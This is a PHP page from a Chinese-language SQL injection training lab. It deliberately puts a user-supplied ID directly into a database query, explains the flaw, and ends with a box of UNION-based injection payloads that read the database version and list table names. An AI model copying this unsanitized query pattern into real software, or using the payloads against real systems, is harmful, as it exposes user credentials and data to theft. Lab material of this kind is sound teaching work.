<?php
session_start();
require_once '../config.php';

// SQL注入漏洞模块
$msg = '';
$result = null;
$columns = [];

// ====== 漏洞：直接拼接 SQL 查询 ======
if (isset($_GET['id'])) {
    $id = $_GET['id']; // 未过滤！
    $sql = "SELECT * FROM users WHERE id = $id";
    $result = $conn->query($sql);
    if ($result && $result->num_rows > 0) {
        $columns = ['ID', '用户名', '密码(哈希)', '角色', '邮箱'];
    } else {
        $msg = "查询无结果或SQL错误";
    }
}
?>
<!DOCTYPE html>
<html lang="zh-CN">
<head><meta charset="UTF-8"><title>💉 SQL注入 - 靶场</title>
<link rel="stylesheet" href="../assets/style.css">
</head>
<body>
<div class="container">
    <h1>💉 SQL注入</h1>
    <div class="vuln-card">
        <h2>📖 漏洞说明</h2>
        <p>代码直接拼接用户输入到SQL查询中：<code>$sql = "SELECT * FROM users WHERE id = $id";</code></p>
        <p><strong>攻击手法：</strong>联合查询(UNION)、布尔盲注、时间盲注、报错注入</p>
    </div>
    <div class="section">
        <h2>🔍 查询用户</h2>
        <form method="GET" style="margin:15px 0;">
            <input type="text" name="id" placeholder="用户ID (例: 1)" style="padding:8px;width:200px;">
            <button type="submit">查询</button>
        </form>
        <div class="code-block">
            <p><strong>当前SQL：</strong>
            <?php if (isset($_GET['id'])): ?>
                <code>SELECT * FROM users WHERE id = <?= htmlspecialchars($_GET['id']) ?></code>
            <?php endif; ?>
            </p>
        </div>
        <?php if ($msg): ?><div style="color:#ff6644;"><?= $msg ?></div><?php endif; ?>
        <?php if ($result && $result->num_rows > 0): ?>
        <table border="1" cellpadding="8" style="border-collapse:collapse;margin:15px 0;width:100%;">
            <tr style="background:#1e2a45;">
                <?php foreach ($columns as $col): ?><th><?= $col ?></th><?php endforeach; ?>
            </tr>
            <?php while($row = $result->fetch_assoc()): ?>
            <tr>
                <td><?= $row['id'] ?></td>
                <td><?= htmlspecialchars($row['username']) ?></td>
                <td><?= htmlspecialchars($row['password']) ?></td>
                <td><?= $row['role'] ?></td>
                <td><?= htmlspecialchars($row['email']) ?></td>
            </tr>
            <?php endwhile; ?>
        </table>
        <?php endif; ?>
        <div class="exploit-box">
            <h3>💥 EXP</h3>
            <pre># UNION注入获取所有用户：
?id=0 UNION SELECT 1,2,3,4,5

# 获取数据库版本：
?id=0 UNION SELECT 1,@@version,3,4,5

# 获取表名：
?id=0 UNION SELECT 1,group_concat(table_name),3,4,5 FROM information_schema.tables WHERE table_schema=database()</pre>
        </div>
    </div>
    <p><a href="../">← 返回首页</a></p>
</div>
</body>
</html>
